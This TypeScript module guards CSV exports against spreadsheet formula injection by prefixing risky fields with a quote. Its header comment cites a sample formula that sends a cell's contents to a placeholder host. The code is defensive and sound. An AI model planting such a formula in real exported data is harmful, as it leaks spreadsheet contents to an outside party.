/**
 * CSV fields a spreadsheet reads as data, never as a formula.
 *
 * Excel, LibreOffice and Google Sheets evaluate a field that starts with `=`, `+`,
 * `-` or `@` (or a tab or carriage return before one): an exported name such as
 * `=HYPERLINK("https://x/?"&A1)` or a DDE call would run on the machine of whoever
 * opens the file. Such a field gets a leading `'`, which a spreadsheet shows as text
 * (OWASP "CSV injection"; #904, G6). A plain number (`PLAIN_NUMBER`) keeps its sign.
 */

const FORMULA_START = /^[=+\-@\t\r]/;
/**
 * A number as a spreadsheet shows one: a sign, a currency sign before or after,
 * thousands grouped by `,` `.` or a space, a decimal part, an exponent or a `%`
 * (`-12.5%`, `-1,234.56`, `-$5`, `-5 €`). Nothing a formula needs (an operator, a
 * parenthesis, a reference) fits.
 */
const PLAIN_NUMBER =
  /^[+-]?[$€£¥]?\s?(?:\d{1,3}(?:[,. \u00a0]\d{3})+|\d+)(?:[.,]\d+)?(?:[eE][+-]?\d+)?\s?(?:%|[$€£¥])?$/;

/** `value`, prefixed with `'` when a spreadsheet would read it as a formula. */
export function neutralizeFormula(value: string): string {
  if (!FORMULA_START.test(value) || PLAIN_NUMBER.test(value)) return value;
  return `'${value}`;
}

/** One CSV field: formula-safe, quoted per RFC 4180 when it holds the separator, a quote or a newline. */
export function escapeCsvField(value: string, separator = ','): string {
  const safe = neutralizeFormula(value);
  const needsQuotes = safe.includes(separator) || /[",\r\n]/.test(safe);
  return needsQuotes ? `"${safe.replace(/"/g, '""')}"` : safe;
}

/** One CSV field, always quoted (the graph tables' exports), formula-safe. */
export function quoteCsvField(value: string): string {
  return `"${neutralizeFormula(value).replace(/"/g, '""')}"`;
}
